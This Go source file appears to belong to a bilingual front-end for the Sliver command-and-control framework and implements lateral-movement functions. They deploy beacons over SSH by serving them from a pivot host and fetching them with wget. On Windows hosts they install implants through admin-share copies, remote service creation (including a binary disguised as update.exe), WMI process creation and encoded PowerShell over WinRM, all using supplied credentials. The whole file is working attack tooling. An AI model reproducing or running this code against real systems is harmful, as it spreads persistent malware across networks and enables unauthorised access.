package app

import (
	"encoding/base64"
	"fmt"
	"strings"
	"time"

	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
)

// ─── Lateral Movement ─────────────────────────────────────────────────────────

// ScriptSSHDeploy deploys a beacon on a remote host via SSH from an active session.
// Equivalent to: upload beacon to pivot host → serve via python http → ssh wget + exec.
// This is the "jump ssh" equivalent.
func (a *App) ScriptSSHDeploy(sessionID, targetHost string, targetPort int, user, pass, beaconPath string) ScriptResult {
	client, err := a.requireClient()
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	if targetPort == 0 {
		targetPort = 22
	}
	a.audit.log("script-ssh-deploy", sessionID, fmt.Sprintf("%s@%s:%d", user, targetHost, targetPort))

	// Step 1: Read the beacon file locally
	beaconData, err := readLocalFile(beaconPath)
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("cannot read beacon file: %v", "无法读取信标文件：%v"), err)}
	}

	// Step 2: Upload beacon to the pivot session's /tmp
	remotePath := fmt.Sprintf("/tmp/.deploy_%d", time.Now().UnixNano()%100000)
	_, err = client.RPC.Upload(a.ctx, &sliverpb.UploadReq{
		Path:    remotePath,
		Data:    beaconData,
		IsIOC:   false,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("upload to pivot failed: %v", "上传到 Pivot 失败：%v"), err)}
	}

	// Step 3: Make it executable
	if _, cerr := client.RPC.Chmod(a.ctx, &sliverpb.ChmodReq{
		Path:     remotePath,
		FileMode: "0755",
		Request:  &commonpb.Request{SessionID: sessionID},
	}); cerr != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("chmod failed: %v", "chmod 失败：%v"), cerr)}
	}

	// Step 4: Start HTTP server on pivot to serve the beacon (random port,
	// interpreter-agnostic).
	httpPort := pivotHTTPPort()

	// Use shell exec to start the http server on the pivot
	_, _ = a.executeShellCmd(sessionID, pivotServeCmd(httpPort))
	time.Sleep(2 * time.Second)

	// Step 5: SSH to target and download + execute
	fileName := fmt.Sprintf(".deploy_%d", time.Now().UnixNano()%100000)
	pivotIP, iperr := a.getPivotInternalIP(sessionID)
	if iperr != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("cannot determine pivot IP: %v", "无法确定 Pivot IP：%v"), iperr)}
	}
	downloadCmd := fmt.Sprintf("wget -q http://%s:%d/%s -O /tmp/%s", pivotIP, httpPort, filepath_Base(remotePath), fileName)
	chmodCmd := fmt.Sprintf("chmod +x /tmp/%s", fileName)
	execCmd := fmt.Sprintf("/tmp/%s &", fileName)

	// Execute via SSH from the implant
	resp1, err1 := client.RPC.RunSSHCommand(a.ctx, &sliverpb.SSHCommandReq{
		Username: user,
		Hostname: targetHost,
		Port:     uint32(targetPort),
		Password: pass,
		Command:  downloadCmd,
		Request:  &commonpb.Request{SessionID: sessionID},
	})

	resp2, err2 := client.RPC.RunSSHCommand(a.ctx, &sliverpb.SSHCommandReq{
		Username: user,
		Hostname: targetHost,
		Port:     uint32(targetPort),
		Password: pass,
		Command:  chmodCmd,
		Request:  &commonpb.Request{SessionID: sessionID},
	})

	resp3, err := client.RPC.RunSSHCommand(a.ctx, &sliverpb.SSHCommandReq{
		Username: user,
		Hostname: targetHost,
		Port:     uint32(targetPort),
		Password: pass,
		Command:  execCmd,
		Request:  &commonpb.Request{SessionID: sessionID},
	})

	output := ""
	if err1 != nil {
		output += fmt.Sprintf(a.uiText("[!] download step failed: %v\n", "[!] 下载步骤失败：%v\n"), err1)
	} else if resp1 != nil {
		output += resp1.StdOut + resp1.StdErr
	}
	if err2 != nil {
		output += fmt.Sprintf(a.uiText("[!] chmod step failed: %v\n", "[!] chmod 步骤失败：%v\n"), err2)
	} else if resp2 != nil {
		output += resp2.StdOut + resp2.StdErr
	}
	if resp3 != nil {
		output += resp3.StdOut + resp3.StdErr
	}
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("ssh exec failed: %v", "SSH 执行失败：%v"), err), Output: output}
	}

	return ScriptResult{
		Success: true,
		Output:  fmt.Sprintf(a.uiText("Beacon deployed on %s@%s via SSH\n%s", "信标已通过 SSH 部署到 %s@%s\n%s"), user, targetHost, output),
	}
}

// ScriptSSHExecSimple runs a single command on a target via SSH from the pivot session.
func (a *App) ScriptSSHExecSimple(sessionID, targetHost string, targetPort int, user, pass, command string) ScriptResult {
	client, err := a.requireClient()
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	if targetPort == 0 {
		targetPort = 22
	}
	a.audit.log("script-ssh-exec", sessionID, fmt.Sprintf("%s@%s:%d %s", user, targetHost, targetPort, command))

	resp, err := client.RPC.RunSSHCommand(a.ctx, &sliverpb.SSHCommandReq{
		Username: user,
		Hostname: targetHost,
		Port:     uint32(targetPort),
		Password: pass,
		Command:  command,
		Request:  &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	output := resp.StdOut
	if resp.StdErr != "" {
		output += "\n" + resp.StdErr
	}
	return ScriptResult{Success: true, Output: output}
}

// ScriptSSHCheck verifies SSH connectivity to a target host from the pivot.
func (a *App) ScriptSSHCheck(sessionID, targetHost string, targetPort int, user, pass string) ScriptResult {
	client, err := a.requireClient()
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	if targetPort == 0 {
		targetPort = 22
	}
	a.audit.log("script-ssh-check", sessionID, fmt.Sprintf("%s@%s:%d", user, targetHost, targetPort))

	// Use the implant's ssh command to check connectivity first
	resp, err := client.RPC.RunSSHCommand(a.ctx, &sliverpb.SSHCommandReq{
		Username: user,
		Hostname: targetHost,
		Port:     uint32(targetPort),
		Password: pass,
		Command:  "id",
		Request:  &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("cannot SSH to %s: %v", "无法通过 SSH 连接到 %s：%v"), targetHost, err)}
	}
	if resp.StdErr != "" && !strings.Contains(resp.StdOut, "uid=") {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("SSH auth failed: %s", "SSH 认证失败：%s"), resp.StdErr)}
	}

	return ScriptResult{
		Success: true,
		Output:  fmt.Sprintf(a.uiText("SSH connectivity confirmed to %s@%s\nResponse: %s\nUse SSH Deploy or Spawn Linux with a beacon path/listener to deploy an agent.", "已确认到 %s@%s 的 SSH 连接\n响应：%s\n请使用 SSH Deploy 或 Spawn Linux，并提供信标路径/监听器来部署代理。"), user, targetHost, resp.StdOut),
	}
}

// ─── Windows Lateral Movement ─────────────────────────────────────────────────

// ScriptPsExec creates a remote service to execute a beacon (like Impacket psexec).
func (a *App) ScriptPsExec(sessionID, targetHost string, targetPort int, user, pass, beaconPath string) ScriptResult {
	a.audit.log("script-psexec", sessionID, targetHost)
	// PsExec via shell: copy binary to admin share then create+start service
	cmds := []string{
		fmt.Sprintf(`net use \\%s\C$ /user:"%s" "%s"`, targetHost, user, pass),
		fmt.Sprintf(`copy /Y "%s" \\%s\C$\Windows\Temp\svc.exe`, beaconPath, targetHost),
		fmt.Sprintf(`sc \\%s create SliverSvc binpath= "C:\Windows\Temp\svc.exe" start= auto`, targetHost),
		fmt.Sprintf(`sc \\%s start SliverSvc`, targetHost),
	}
	cmd := strings.Join(cmds, " & ")
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("PsExec to %s:\n%s", "PsExec 目标 %s：\n%s"), targetHost, output)}
}

// ScriptWMIExec runs a command via WMI on a remote Windows host.
func (a *App) ScriptWMIExec(sessionID, targetHost string, targetPort int, user, pass, command string) ScriptResult {
	a.audit.log("script-wmi-exec", sessionID, targetHost)
	if command == "" {
		command = "whoami"
	}
	cmd := fmt.Sprintf(`wmic /node:"%s" /user:"%s" /password:"%s" process call create "%s"`, targetHost, user, pass, command)
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("WMI Exec on %s:\n%s", "WMI 执行目标 %s：\n%s"), targetHost, output)}
}

// ScriptWinRMExec runs a command via WinRM (PowerShell Remoting).
func (a *App) ScriptWinRMExec(sessionID, targetHost string, targetPort int, user, pass, command string) ScriptResult {
	a.audit.log("script-winrm-exec", sessionID, targetHost)
	if command == "" {
		command = "whoami; hostname"
	}
	psScript := fmt.Sprintf(`Set-Item WSMan:\localhost\Client\TrustedHosts -Value '%s' -Force -ErrorAction SilentlyContinue; $sec = ConvertTo-SecureString '%s' -AsPlainText -Force; $cred = New-Object System.Management.Automation.PSCredential('%s', $sec); Invoke-Command -ComputerName '%s' -Credential $cred -ScriptBlock { %s }`, targetHost, pass, user, targetHost, command)

	// Encode to UTF-16LE base64 for powershell -EncodedCommand
	var utf16 []byte
	for _, r := range psScript {
		utf16 = append(utf16, byte(r), byte(r>>8))
	}
	encoded := base64.StdEncoding.EncodeToString(utf16)

	cmd := fmt.Sprintf("powershell.exe -ExecutionPolicy Bypass -NoProfile -EncodedCommand %s", encoded)
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("WinRM on %s:\n%s", "WinRM 目标 %s：\n%s"), targetHost, output)}
}

// ScriptSCDeploy creates and starts a remote service.
func (a *App) ScriptSCDeploy(sessionID, targetHost string, targetPort int, user, pass, beaconPath string) ScriptResult {
	a.audit.log("script-sc-deploy", sessionID, targetHost)
	svcName := fmt.Sprintf("Svc%d", time.Now().UnixNano()%10000)
	cmds := []string{
		fmt.Sprintf(`sc \\%s create %s binpath= "%s" start= auto`, targetHost, svcName, beaconPath),
		fmt.Sprintf(`sc \\%s start %s`, targetHost, svcName),
	}
	cmd := strings.Join(cmds, " & ")
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("Service %s on %s:\n%s", "服务 %s（%s）：\n%s"), svcName, targetHost, output)}
}

// ScriptSMBUploadExec copies a beacon via SMB C$ share then executes it.
func (a *App) ScriptSMBUploadExec(sessionID, targetHost string, targetPort int, user, pass, beaconPath string) ScriptResult {
	a.audit.log("script-smb-upload", sessionID, targetHost)
	remotePath := `C:\Windows\Temp\update.exe`
	cmds := []string{
		fmt.Sprintf(`net use \\%s\C$ "%s" /user:%s`, targetHost, pass, user),
		fmt.Sprintf(`copy /Y "%s" "\\%s\C$\Windows\Temp\update.exe"`, beaconPath, targetHost),
		fmt.Sprintf(`wmic /node:"%s" /user:"%s" /password:"%s" process call create "%s"`, targetHost, user, pass, remotePath),
	}
	cmd := strings.Join(cmds, " & ")
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("SMB+Exec to %s:\n%s", "SMB+Exec 目标 %s：\n%s"), targetHost, output)}
}
